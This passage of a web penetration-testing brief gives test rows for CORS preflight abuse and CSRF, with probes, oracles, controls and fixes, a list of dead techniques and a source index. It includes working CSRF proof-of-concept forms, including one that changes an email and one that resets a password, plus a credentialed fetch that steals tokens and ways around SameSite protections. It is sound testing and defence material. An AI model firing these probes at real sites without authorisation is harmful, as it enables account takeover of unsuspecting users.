**Source.** [portswigger.net/web-security/cors](https://portswigger.net/web-security/cors) (intranets and CORS without credentials, accessed 2026-11-27); [Chrome LNA](https://developer.chrome.com/blog/local-network-access) 2025-06-09 (a *mitigating* change, and the reason this row's severity is dropping).

---

#### CO-05 â€” Preflight-cache abuse / stale preflight

**Situation.** A permissive `OPTIONS` handler combined with a long `Access-Control-Max-Age`.
**Mistake.** The preflight approves a method/header set the actual endpoint later rejects â€” or approves for 2 h, so a tightened policy does not take effect for existing visitors.

**Probe.** Send `OPTIONS /api/<sensitive>` + `Origin: https://attacker.test` + `Access-Control-Request-Method: PUT` + `Access-Control-Request-Headers: x-anything`; read `Access-Control-Allow-Methods`, `-Headers`, `-Max-Age`.

**Oracle (vulnerable).** `Allow-Methods` includes methods the endpoint does not need (e.g. `PUT`, `DELETE`), `Allow-Headers: *`, and `Max-Age` in the thousands â€” i.e. a broad, long-lived grant.
**Oracle (absent).** `Allow-Methods` lists only what is used, `Allow-Headers` is enumerated, `Max-Age` is small or absent (default 5 s).

**Positive control.** The same `OPTIONS` without `Origin` should not return CORS headers â€” proving the response is a preflight answer, not a generic `Allow` header.

**Kill mechanism.** The preflight mirrors only the requested method/headers when they are on an allowlist, and `Max-Age` stays small. Observation: `Allow-Methods` equals the single requested method, `Allow-Headers` enumerates, `Max-Age` â‰¤ 600.

**Source.** [MDN Access-Control-Max-Age](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Access-Control-Max-Age) (modified 2025-11-21; caps and 5 s default); [portswigger.net/web-security/cors](https://portswigger.net/web-security/cors) (preflight section, accessed 2026-11-27).

---

## 6. CSRF

### 6.1 The modern constraint set

1. **SameSite default is Lax in Chrome** (VERIFIED, [Chromium SameSite FAQ](https://www.chromium.org/updates/same-site/faq/), accessed 2026-11-27): cookies without a `SameSite` attribute are treated as `Lax`. Other browsers differ, and Chrome on iOS uses WebKit and "does not currently enforce the new defaults".
2. **The Lax+POST window is real and still shipping** (VERIFIED, same FAQ): "a cookie that is at most 2 minutes old will be sent on a top-level cross-site POST request. However, if you rely on this behavior, you should update these cookies with the `SameSite=None; Secure` attributes". The FAQ calls it "purely a temporary solution" â€” it has not been removed as of 2026, so it remains a live bypass for a freshly-set session.
3. **SameSite is site-scoped, not origin-scoped** (VERIFIED, [PortSwigger SameSite bypass](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions)): `app.example.com` â†’ `intranet.example.com` is same-site, so any XSS on a sibling domain bypasses `Lax`/`Strict` entirely. Scheme change (`https`â†’`http`) is cross-site.
4. **`Strict` falls to an on-site gadget**: a client-side redirect built from a parameter produces a same-site request that carries all cookies; a *server-side* redirect does not (the browser remembers the request was cross-site).
5. **JSON endpoints**: `enctype="text/plain"` lets a form send a body that *looks* like JSON, because the mandatory `=` can be hidden inside a dummy string.

### 6.2 The rows

#### CS-01 â€” No token, `SameSite` absent, state-changing POST

**Situation.** Any form/API POST that changes state, with no anti-CSRF token.
**Mistake.** The request is authenticated solely by an ambient cookie.

**Probe.** Build the cross-site form and submit it from a page on another origin:

```html
<form action="https://TARGET/account/email" method="POST">
  <input name="email" value="attacker@example.org">
</form>
<script>document.forms[0].submit()</script>
```

**Oracle (vulnerable).** The action takes effect (email changed â€” verify by logging in as the test user), and the audit log shows the change came from a cross-site request.
**Oracle (absent).** `403` with a CSRF failure reason, or the action is refused because no token was supplied.

**Positive control.** The same POST with a valid token and same-origin `Origin` must succeed â€” proving the endpoint is functional and the failure is CSRF-specific, not a broken test account.

**Kill mechanism.** A per-request token bound to the session, validated on every unsafe method, plus `SameSite=Lax`/`Strict` on the session cookie. Observation: `403` + a CSRF-specific error, and the same request with a valid token succeeds.

**Source.** [portswigger.net/web-security/csrf/bypassing-token-validation](https://portswigger.net/web-security/csrf/bypassing-token-validation) (accessed 2026-11-27); [Chromium SameSite FAQ](https://www.chromium.org/updates/same-site/faq/) (accessed 2026-11-27).

---

#### CS-02 â€” Lax bypass via top-level GET

**Situation.** `SameSite=Lax` (or default) session cookie, and a state-changing endpoint that also accepts GET.
**Mistake.** Lax sends cookies on top-level GET navigations, so `GET /account/transfer?...` is fully authenticated.

**Probe.** `document.location = 'https://TARGET/account/transfer?recipient=attacker&amount=1'` from a cross-site page (top-level navigation). Framework method-override variant: a GET form with `_method=POST` (Symfony) or the framework's equivalent.

**Oracle (vulnerable).** The transfer happens; the response is the post-action page, not a login page.
**Oracle (absent).** `405`/`403`, or the action requires POST, or the request is redirected to login.

**Positive control.** The same URL pasted into the address bar while logged in must perform the action â€” proving GET is state-changing. If GET is refused even same-site, the row closes.

**Kill mechanism.** Unsafe actions are POST-only (and enforced server-side), so a GET cannot change state; plus `SameSite=Lax` then blocks the cross-site POST. Observation: `GET` returns `405 Method Not Allowed` and the state is unchanged.

**Source.** [portswigger.net/web-security/csrf/bypassing-samesite-restrictions](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions) ("Bypassing SameSite Lax restrictions using GET requests", accessed 2026-11-27).

---

#### CS-03 â€” Lax+POST (2-minute window)

**Situation.** An endpoint that only accepts POST, session cookie set without `SameSite` (so Chrome treats it as `Lax` **with** the Lax+POST exception).
**Mistake.** The exception sends the cookie on a top-level cross-site POST while the cookie is â‰¤ 2 minutes old.

**Probe.** Timing-dependent, two-step: (1) force a fresh session cookie immediately before the attack â€” e.g. have the victim hit an endpoint that re-issues the session cookie (`/login` completion, or any `Set-Cookie` refresh) inside your attack page via a top-level navigation or a same-site request; (2) within 120 s, submit the cross-site POST form.

**Oracle (vulnerable).** The POST is authenticated and the action takes effect. Re-running the same attack >2 min after the cookie was set fails â€” that *difference* is the proof it is the Lax+POST window and not a missing `SameSite`.
**Oracle (absent).** Both the <2 min and >2 min attempts fail (`403`/login), or the cookie is `SameSite=Lax` explicitly set (no exception applies to explicitly-set Lax â€” INFERRED from the FAQ's wording "cookies that do not specify a SameSite attribute").

**Positive control.** The >2 min attempt must fail while the <2 min attempt succeeds. If both succeed, `SameSite` is `None`/absent entirely and the finding is CS-01, not CS-03. If both fail, the endpoint has a token.

**Kill mechanism.** The session cookie is explicitly `SameSite=Lax`/`Strict` (the exception only applies to cookies without the attribute) **and** the endpoint has a token. Observation: explicit `SameSite=Lax` in `Set-Cookie`, and the <2 min attempt is refused.

**Source.** [Chromium SameSite FAQ](https://www.chromium.org/updates/same-site/faq/) (Lax+POST mitigation, accessed 2026-11-27); corroborating secondary: [Jorian Woltjer](https://book.jorianwoltjer.com/web/client-side/cross-site-request-forgery-csrf) (accessed 2026-11-27).

---

#### CS-04 â€” `SameSite=Strict` bypass via on-site gadget

**Situation.** `Strict` session cookie plus any client-side redirect that takes its target from a parameter.
**Mistake.** The gadget produces a request the browser considers same-site, so `Strict` cookies are attached.

**Probe.** Find a client-side redirect (`location = params.get('next')`, `location.hash` handling, a router that navigates from a query parameter), then chain: cross-site navigation â†’ gadget page with `?next=/account/email?email=attacker@example.org` â†’ the gadget's navigation carries the cookie.

**Oracle (vulnerable).** The second hop is authenticated and performs the action.
**Oracle (absent).** The gadget's navigation is unauthenticated (`401`/login), or no client-side redirect exists.

**Positive control.** The gadget URL opened directly in a logged-in tab must navigate as expected â€” proving the gadget fires. Then confirm a *server-side* redirect of the same shape does **not** carry the cookie (that asymmetry proves you found a client-side gadget, not a server redirect).

**Kill mechanism.** No client-side redirect consumes attacker-controllable input; navigation targets are server-issued or allowlisted. Observation: the gadget either does not exist or resolves only to fixed paths, and the `Strict` cookie is absent on the second hop.

**Source.** [portswigger.net/web-security/csrf/bypassing-samesite-restrictions](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions) ("Bypassing SameSite restrictions using on-site gadgets"; note the server-side-redirect caveat, accessed 2026-11-27).

---

#### CS-05 â€” Token not bound to the session (global token pool)

**Situation.** The app validates *a* token but not *the user's* token.
**Mistake.** Tokens are accepted from a global pool, so the attacker's own valid token works in the victim's request.

**Probe.** Two-account test: log in as attacker, capture a token from the attacker's form; then, as the victim, submit the victim's action with the *attacker's* token (intercept and swap).

**Oracle (vulnerable).** The victim's request succeeds with the attacker's token.
**Oracle (absent).** `403` â€” token/session mismatch.

**Positive control.** The victim's own token must succeed, and the attacker's token must fail *when the attacker's session cookie is also present but the victim's session is not* â€” i.e. establish that token and session are normally paired.

**Kill mechanism.** The token is derived from (or stored against) the session and compared server-side. Observation: `403` on the swapped token, `200` on the matched pair.

**Source.** [portswigger.net/web-security/csrf/bypassing-token-validation](https://portswigger.net/web-security/csrf/bypassing-token-validation) ("CSRF token is not tied to the user session", accessed 2026-11-27).

---

#### CS-06 â€” Token tied to a non-session cookie / double-submit

**Situation.** Token validated against a *cookie* (double-submit), where the cookie is not the session cookie.
**Mistake.** Any cookie-setting primitive (on any sibling domain with suitable scope) lets the attacker plant both the cookie and the matching parameter.

**Probe.** Find any endpoint on `*.target.test` that sets a cookie whose `Domain` covers the target (a `Set-Cookie` from `staging.target.test` with `Domain=.target.test` is the textbook case). Plant `csrf=<attacker-chosen>` and submit the action with `csrf=<attacker-chosen>` in the body.

**Oracle (vulnerable).** The action succeeds with an attacker-invented token (no server-side record of it exists).
**Oracle (absent).** `403`, because the server keeps a record of issued tokens, or the cookie is `__Host-`-prefixed (no `Domain`, path `/`).

**Positive control.** The legitimate double-submit (server-issued token in both cookie and body) must succeed â€” proving the mechanism is double-submit and not session-bound.

**Kill mechanism.** The token is bound to the session server-side (not merely compared cookie-to-body), or the CSRF cookie is `__Host-`-prefixed with `Secure; Path=/` and no `Domain`. Observation: the planted token fails, and `Set-Cookie` shows `__Host-` prefix / no `Domain`.

**Source.** [portswigger.net/web-security/csrf/bypassing-token-validation](https://portswigger.net/web-security/csrf/bypassing-token-validation) ("tied to a non-session cookie", "simply duplicated in a cookie"; the cross-subdomain cookie-scope note, accessed 2026-11-27).

---

#### CS-07 â€” JSON CSRF via `enctype="text/plain"`

**Situation.** A JSON endpoint that also accepts `text/plain` (or no `Content-Type`), with cookie auth and no token.
**Mistake.** A form can produce a body that parses as JSON, and a "simple" content type triggers no preflight.

**Probe.**

```html
<form id=f action="https://TARGET/reset_password" method="POST" enctype="text/plain">
  <input type="text" name='{"password":"pwned","dummy":"' value='"}'>
</form>
<script>f.submit()</script>
```

Body produced: `{"password":"pwned","dummy":"="}` â€” valid JSON whose `dummy` absorbs the mandatory `=`.

**Oracle (vulnerable).** The password changes. Variant probes if `text/plain` is rejected: omit `Content-Type` entirely via `fetch` with a `Blob` (`new Blob(['{"password":"pwned"}'])`), or use `application/x-www-form-urlencoded` with `obj[key]=value` syntax if the server accepts form-encoded.
**Oracle (absent).** `415 Unsupported Media Type`, or a parse error, or the action requires a token.

**Positive control.** `POST` the same body with `Content-Type: application/json` and a valid token/session â€” must succeed, proving the endpoint and body shape are right. If the JSON body with correct content type fails, the test body is wrong.

**Kill mechanism.** The endpoint strictly requires `application/json` (returns `415` otherwise), validates a token, and/or checks `Origin`/`Sec-Fetch-Site`. Observation: `415` for `text/plain`, `403` for missing token.

**Source.** [Jorian Woltjer, CSRF â€” Preflight & Content Types](https://book.jorianwoltjer.com/web/client-side/cross-site-request-forgery-csrf) (accessed 2026-11-27; the `text/plain` form and the `{"password=â€¦","dummy":"="}` construction); OWASP notes that "only accepting POST" is not a defence â€” [OWASP CSRF](https://community.owasp.org/attacks/csrf) (accessed 2026-11-27).

---

#### CS-08 â€” Login CSRF

**Situation.** A login form that accepts a cross-site POST (no token, or token not required for unauthenticated sessions).
**Mistake.** The victim is logged into the *attacker's* account, so subsequent data the victim enters lands in the attacker's account.

**Probe.** Cross-site form POST to `/login` with the attacker's credentials; then, as the victim, navigate to the target and check which account is active.

**Oracle (vulnerable).** The victim's browser is authenticated as the attacker (the account page shows the attacker's email).
**Oracle (absent).** The login POST is refused cross-site (`403`), or requires a token issued to the pre-login session.

**Positive control.** The same POST same-origin succeeds and logs in â€” proving the credentials and form shape are valid.

**Kill mechanism.** Login POST requires a token bound to the pre-auth session, and/or `SameSite=Lax` on any session cookie set before login, and `Origin` validation. Observation: `403` cross-site, `200` same-origin.

**Source.** [OWASP CSRF â€” login CSRF](https://community.owasp.org/attacks/csrf) (accessed 2026-11-27: "The attacker forces a non-authenticated user to log in to an account the attacker controls"). Note the OWASP page's framing: "this is not true of login CSRF" â€” the victim's own privileges are not inherited, which is why this is a separate row.

---

#### CS-09 â€” CORS-based token theft (CSRF defence bypass)

**Situation.** A CSRF token stored in a readable location and a CORS misconfiguration on the endpoint that returns it.
**Mistake.** The CORS flaw (CO-01/CO-03) lets the attacker *read* the token, so the CSRF defence collapses.

**Probe.** From the attacker origin: `fetch('https://TARGET/api/me',{credentials:'include'})` and read the JSON for a token field (or fetch the HTML form page and parse the hidden input).

**Oracle (vulnerable).** The response body is readable cross-origin and contains the token (or a page containing it).
**Oracle (absent).** CORS blocks the read, or the token is not in any cross-origin-readable response.

**Positive control.** Same-origin fetch reads the token (proving it is there), and `Origin: https://attacker.test` is refused (proving the CORS block is real and not a network error).

**Kill mechanism.** The token-bearing endpoint is not CORS-readable (exact allowlist, no `ACAC: true` for third parties), and the token is delivered only in the same-origin HTML. Observation: `ACAO` absent for the attacker origin; the token page is `text/html` with no CORS headers.

**Source.** [portswigger.net/web-security/cors](https://portswigger.net/web-security/cors) (CORS is not a CSRF defence; token theft via CORS, accessed 2026-11-27); [portswigger.net/web-security/csrf/bypassing-token-validation](https://portswigger.net/web-security/csrf/bypassing-token-validation) (token transmission matters).

---

## 7. Dead techniques (do not spend budget here)

Each entry gives why it is dead and what to do instead. "Dead" means *as a detector or as a filed finding*, not "the underlying bug class is gone".

| Technique | Why it is dead | Do instead |
|---|---|---|
| `Transfer-Encoding: xchunked` / space-before-colon CL.TE as a *first* probe | WAFs regex-block obfuscated TE and request-looking bodies; Kettle: the probe "will probably fail even if your target is actually vulnerable" (2025) | Parser-discrepancy scan (V-H/H-V, Â§1.2), then CL.0, then Expect (SM-10) |
| Timeout-only desync detection | "heavily fingerprinted and blocked by WAFs" (Kettle 2025); also the #1 source of false positives | Pair every timing probe with a marked follow-up request on the same connection |
| `/robots.txt` as the universal detection gadget | does not exist on every target (Kettle 2025) | Use a reflection/redirect gadget on the actual target, or `HEAD`+`Range` over-read |
| `Access-Control-Allow-Origin: *` **with** `Access-Control-Allow-Credentials: true` filed as a finding | The browser *refuses* to expose the body in that combination (MDN, 2025-07-04). It is a misconfiguration with no direct exploit | Check for origin *reflection* with `ACAC: true` (CO-01); `*` alone is only interesting for unauthenticated intranet pivots (CO-04) |
| `X-Forwarded-Host` cache poisoning on Cloudflare | `x-forwarded-host` is in Cloudflare's **default cache key** (2026 docs) â€” the canary will never be served to a header-free request | Use a custom reflected header, or attack the extension/delimiter rule (CP-03) instead |
| Cache "poisoned" because a repeat fetch shows the payload | Repeat fetch with the *same* header hits the entry the attacker created â€” that is not poisoning | Clean-fetch diff: fetch without the header (and without the buster) and require a `HIT` |
| `SameSite=None` cookie + top-level POST treated as CSRF | `None` is *supposed* to send cookies cross-site; that is the site's declared choice, and without a token gap it is not a finding | Look for the token gap (CS-01/CS-05/CS-06) or a state-changing GET (CS-02) |
| `Referer`-based defence bypass as a headline finding | Referer can be suppressed entirely by policy, so "missing Referer" is normal; the check is only a weakness if it *fails open* | Test the fail-open case: omit `Referer` entirely and see if the action proceeds |
| `X-Forwarded-For: 127.0.0.1` for admin access | Almost always a dead end since frameworks moved to explicit trusted-proxy config (Express `trust proxy` default `false`; Spring requires `ForwardedHeaderFilter`) | Test the *deployment's* actual trust config via the precedence table (Â§3.2); check `X-Original-URL`/`X-Rewrite-URL` support instead |
| ESI `<esi:include>` on any CDN | Only Akamai/Fastly/Varnish-with-ESI/Squid process ESI; most modern edges do not, and the tag is inert | Confirm ESI processing with `<esi:comment>` first (CP-05 positive control) |
| Generic "CRLF injection" on JSON APIs | JSON encoders escape control characters; the reflected value arrives as `\r\n` text, not bytes | Target header *sinks* (Location/Set-Cookie/filename) and proxy path decoding (HI-01/02/03) |
| `Host` header reflection â†’ XSS filed as XSS | An attacker cannot make a victim's browser send a chosen `Host`; reflected Host XSS is not exploitable on its own | Chain it with a cache (HH-02) or with password reset (HH-01) |
| HTTP/3 desync probes without a named product | Only CVE-2026-33555 (HAProxy+QUIC) is a verified, reproducible primitive; the rest is research-stage | Check HAProxy version + `USE_QUIC=1` + `http-reuse always` (SM-15a); otherwise do not probe H3 for smuggling |
| `OPTIONS *` / `TRACE` as findings | `TRACE` is disabled nearly everywhere and `OPTIONS *` reveals little; neither pays | Spend the request on `Expect: asdf` â†’ `417` (a real injection oracle) instead |

---

## 8. Source index (what was actually read this run)

Primary research:

- Kettle, *HTTP/1.1 must die: the desync endgame*, PortSwigger â€” 2025-08-06, upd. 2025-10-17 â€” [portswigger.net/research/http1-must-die](https://portswigger.net/research/http1-must-die)
- Stacey & Righi, *CRLF-Powered Desync Attacks: Beheading HTTP Streams*, PortSwigger â€” 2026-08-05 â€” [portswigger.net/research/crlf-powered-desync-attacks](https://portswigger.net/research/crlf-powered-desync-attacks)
- Doyhenard, *Gotta cache 'em all*, PortSwigger â€” 2024-08-08, upd. 2026-01-08 â€” [portswigger.net/research/gotta-cache-em-all](https://portswigger.net/research/gotta-cache-em-all)
- r3verii, *HAProxy HTTP/3 â†’ HTTP/1 Desync* (CVE-2026-33555) â€” 2026-04-14 â€” [r3verii.github.io](https://r3verii.github.io/cve/2026/04/14/haproxy-h3-standalone-fin-smuggling.html)
- Imperva, *Smuggling Requests with Chunked Extensions* â€” 2025-08-21 â€” [imperva.com](https://www.imperva.com/blog/smuggling-requests-with-chunked-extensions-a-new-http-desync-trick)
- Bishop Fox, *h2c Smuggling* â€” 2020-09-08 â€” [bishopfox.com](https://bishopfox.com/blog/h2c-smuggling-request)
- Datadog Security Labs, *CVE-2025-29927 Next.js middleware bypass* â€” 2025-03-28 â€” [securitylabs.datadoghq.com](https://securitylabs.datadoghq.com/articles/nextjs-middleware-auth-bypass/)

Advisories and CVE records:

- Akamai, *CVE-2025-32094* â€” 2025-08-06 â€” [akamai.com](https://www.akamai.com/newsroom/security-advisories/cve-2025-32094-http-request-smuggling)
- Akamai, *CVE-2025-66373* â€” 2025-12-02 â€” [akamai.com](https://www.akamai.com/blog/security/cve-2025-66373-http-request-smuggling-chunked-body-size)
- Praetorian, *CVE-2025-55315 Kestrel* â€” 2026-04-29 â€” [praetorian.com](https://www.praetorian.com/advisories/aspnet-core-kestrel-request-smuggling); NVD â€” [nvd.nist.gov](https://nvd.nist.gov/vuln/detail/CVE-2025-55315)
- Apache Traffic Server security release (CVE-2025-31699, CVE-2025-55702, CVE-2026-111809/111816/111817) â€” 2026-10 â€” [trafficserver.apache.org](https://trafficserver.apache.org/security-2026-10.html)
- GitHub Security Advisory, *CVE-2025-53628 trailer merge* â€” 2025-07-10 â€” [GHSA-j6p8-779x-p5pw](https://github.com/yhirose/cpp-httplib/security/advisories/GHSA-j6p8-779x-p5pw)
- Symfony, *CVE-2026-45067 SMTP/CRLF header injection* â€” 2026-05-20 â€” [symfony.com](https://symfony.com/blog/cve-2026-45067-email-header-smtp-command-injection-via-crlf-in-symfony-component-mime-address)
- VulnCheck, *CVE-2026-119417 CakePHP bare CR/LF* â€” 2026-10-30 â€” [vulncheck.com](https://www.vulncheck.com/advisories/cakephp-through-5.4.3-email-header-injection-via-bare-cr-lf-in-smtptransport-and-mailtransport)
- CVE-2024-34351 Next.js SSRF â€” 2024-05-09 â€” [cve.org](https://www.cve.org/CVERecord?id=CVE-2024-34351)

Standards:

- RFC 9112 (HTTP/1.1) Â§2.2, Â§3.2, Â§6.1, Â§6.3, Â§7.1.2, Â§9.3, Â§11.1, Â§11.2 â€” 2022-06 â€” [rfc-editor.org](https://www.rfc-editor.org/rfc/rfc9112.html)
- RFC 9113 (HTTP/2) Â§8.1, Â§8.2.2, Â§3.2 â€” 2022-06
- RFC 9114 (HTTP/3) Â§3.3 â€” 2022-06 â€” [httpwg.org](https://httpwg.org/specs/rfc9114.html)
- RFC 9111 (HTTP caching) Â§4, Â§4.1 â€” 2022-06
- RFC 6266 (Content-Disposition) Â§4.3 â€” 2011-09 â€” [rfc-editor.org](https://www.rfc-editor.org/rfc/rfc6266)
- ESI Language Specification 1.0, W3C Note â€” 2001-08-04 â€” [w3.org/TR/esi-lang](https://www.w3.org/TR/esi-lang/)
- CWE-117 log injection â€” upd. 2025-12-11 â€” [cwe.mitre.org](https://cwe.mitre.org/data/definitions/117.html)

Vendor documentation (all accessed 2026-11-27):

- Cloudflare, [Cache Keys](https://developers.cloudflare.com/cache/how-to/cache-keys/); [cache responses / CF-Cache-Status](https://developers.cloudflare.com/cache/concepts/cache-responses/); [default cache behaviour](https://developers.cloudflare.com/cache/concepts/default-cache-behavior/)
- AWS, [Understand the cache key](https://docs.aws.amazon.com/AmazonCloudFront/latest/DeveloperGuide/understanding-the-cache-key.html)
- Fastly, [Checking cache](https://www.fastly.com/documentation/guides/full-site-delivery/caching/checking-cache)
- Azure, [Front Door caching](https://learn.microsoft.com/en-us/azure/frontdoor/front-door-caching)
- nginx, [ngx_http_core_module](https://nginx.org/en/docs/http/ngx_http_core_module.html) (`$host` precedence, `$http_` arbitrary header)
- Django, [`ALLOWED_HOSTS`](https://docs.djangoproject.com/en/5.2/ref/settings/#allowed-hosts)
- Rails, [`ActionDispatch::HostAuthorization`](https://api.rubyonrails.org/classes/ActionDispatch/HostAuthorization.html)
- Spring, [Web MVC filters / forwarded headers](https://docs.spring.io/spring-framework/reference/web/webmvc/filters.html)
- Express, [Behind proxies](https://expressjs.com/en/guide/behind-proxies.html)
- Chromium, [SameSite FAQ](https://www.chromium.org/updates/same-site/faq/)
- Chrome, [Local Network Access](https://developer.chrome.com/blog/local-network-access) â€” 2025-06-09
- MDN, [Access-Control-Max-Age](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Access-Control-Max-Age) (2025-11-21); [ACAO `*` with credentials](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CORS/Errors/CORSNotSupportingCredentials) (2025-07-04); [Trailer](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Trailer) (2025-07-04)

Academy / secondary (accessed 2026-11-27):

- PortSwigger Web Security Academy: [request smuggling](https://portswigger.net/web-security/request-smuggling), [request tunnelling](https://portswigger.net/web-security/request-smuggling/advanced/request-tunnelling), [cache poisoning design flaws](https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws), [cache poisoning implementation flaws](https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws), [web cache deception](https://portswigger.net/web-security/web-cache-deception), [CORS](https://portswigger.net/web-security/cors), [CSRF token validation](https://portswigger.net/web-security/csrf/bypassing-token-validation), [SameSite bypass](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions), [Host header](https://portswigger.net/web-security/host-header), [Host header exploiting](https://portswigger.net/web-security/host-header/exploiting), [password reset poisoning](https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning)
- Jorian Woltjer, *CSRF* (Practical CTF) â€” [book.jorianwoltjer.com](https://book.jorianwoltjer.com/web/client-side/cross-site-request-forgery-csrf)
- OWASP, *CSRF* â€” [community.owasp.org/attacks/csrf](https://community.owasp.org/attacks/csrf)
- Tenable WAS plugin 114398 (ESI) â€” 2024-08-12 â€” [tenable.com](https://www.tenable.com/plugins/was/114398); GoSecure, *Beyond XSS: ESI Injection* â€” 2018-04-03 â€” [gosecure.ai](https://gosecure.ai/blog/2018/04/03/beyond-xss-edge-side-include-injection)

### 8.1 Explicit gaps (what this brief does not establish)

1. **HTTP/3 connection contamination (SM-15b)** â€” no reproducible probe, no named vulnerable product. Research-stage; do not write a recipe row yet.
2. **Pause-based desync timings (SM-14)** â€” section exists in the Academy; exact timeout values were not fetched. Measure per target.
3. **Per-CDN static-extension lists (CP-03)** â€” Cloudflare's list is published as an image in the 2024 paper; no text list was verified. Probe empirically.
4. **Akamai/Fastly/Varnish cache-key internals** â€” only the Cloudflare, CloudFront, Fastly-debug and Azure behaviours are verified here. Akamai's key is readable via `Pragma: akamai-x-get-cache-key` but the *composition* rules are site-specific.
5. **`X-Original-URL` / `X-Rewrite-URL`** â€” no 2024-2026 CVE verified; behaviour is documented only by scanner vendors. Treat as config-dependent, mark `INFERRED` in any row.
6. **Log injection product impact** â€” CWE-117 is solid as a class; no 2024-2026 named-product CVE was verified.
7. **`Content-Disposition: filename`** â€” RFC 6266 quoting is verified; no 2024-2026 CVE for the sink was verified. The row (HI-03) is a class-level probe, not an incident report.

### 8.2 Suggested next steps for the recipe layer

- Port SM-01â€¦SM-15 into `recipes/http_request_smuggling.yaml` as `where` rows, keeping the **positive control** as the `kill.control` string and the **"absent" oracle** as `kill.observation`. The existing recipe already has the right archetype (`differential`) and a `te_obfuscation` stage; SM-03, SM-09 and SM-10 are the rows it is missing.
- Add `recipes/header_injection.yaml` rows for HI-01 (proxy path decode â€” the highest-yield 2026 variant) and HI-04 (SMTP, with the "received message is the only oracle" rule).
- `recipes/host_header.yaml`: encode the precedence table (Â§3.2) as a `fingerprint` stage â€” the framework identifies which probe is worth sending, which is cheaper than sending all four.
- `recipes/cache_poisoning.yaml`: the per-CDN table (Â§4.3) should become a `probe_profile` keyed on the detected CDN, so the agent does not send Cloudflare's keyed headers as poisoning candidates.
- `recipes/cors_misconfiguration.yaml`: make CO-01's positive control mandatory in the gate â€” the most common false positive in this class is filing `*` + credentials.
- `recipes/csrf.yaml`: CS-03 (Lax+POST) needs a *time* dimension in the probe; the recipe schema currently has no way to express "the second attempt must fail", so either add a `retry_after` field or keep CS-03 as prose.


---

